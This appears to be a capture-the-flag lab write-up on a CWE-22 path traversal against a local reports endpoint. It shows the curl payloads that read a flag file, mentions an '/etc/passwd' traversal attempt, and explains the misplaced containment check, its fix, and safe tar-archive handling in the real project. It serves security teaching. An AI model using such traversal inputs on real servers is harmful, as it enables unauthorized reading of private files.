# 3. Report Card: path traversal

**Class:** CWE-22, path traversal · **Endpoint:** `GET /reports?file=`

## Recon

Saved reports are fetched by file name:

```bash
curl -s -b jar 'http://127.0.0.1:8765/reports?file=brief-2026-12.html'
```

The challenge brief says that the lab keeps `private/flag.txt` beside
`reports/`. The question is whether the file name can climb out of the reports
directory.

## Exploit

```bash
curl -s -b jar -G http://127.0.0.1:8765/reports \
  --data-urlencode 'file=../private/flag.txt'
# SSLAB{traversal-…}
```

The `--data-urlencode` matters less than it looks. The server decodes the query
string before it builds the path, so `..%2Fprivate%2Fflag.txt` and a literal
`../` both work.

## Root cause

```python
reports = (self.root / "reports").resolve()
wanted = (reports / name).resolve()
fence = self.root.resolve()  # the bug: should be `reports`
if not wanted.is_relative_to(fence):
    ...
```

The code resolves the path, which is the right move, but then checks it against
the wrong directory. The fence is the lab's whole root, not `reports/`, so
`../private/` passes. This is a common real-world variant: a containment check
exists, and the wrong directory was passed to it.

That same fence is also why this lab can't be turned against your own machine.
`../../../etc/passwd` and absolute paths fall outside the lab root and are
refused, which
[`test_traversal_never_leaves_the_labs_own_directory`](../../tests/test_the_lab_falls_to_each_exploit_and_not_to_its_fix.py)
checks.

## Fix

Resolve first, then require that the result sits inside the directory the
feature is meant to serve:

```python
if not wanted.is_relative_to(reports) or not wanted.is_file():
    return None
```

Resolving before the check matters. A check on the raw string misses symlinks
and `a/../../` forms. Better still, don't accept a path at all: look the report
up by an id in a table of known files.

## In the real StonkSmith

StonkSmith serves no files over HTTP. The closest risk is
`stonksmithdb backup restore`, which reads a tar archive whose member names an
attacker could choose. That is CVE-2007-4559, Python's `tarfile` traversal bug.
[`etc/backup.py`](../../src/stonksmith/etc/backup.py) never calls `extractall`.
It checks each member name against three allowed shapes before reading a byte,
reads only regular files, and writes only into a new directory.
[`test_a_hostile_archive_is_refused.py`](../../tests/test_a_hostile_archive_is_refused.py)
builds the archives an attacker would and asserts that each one is refused.
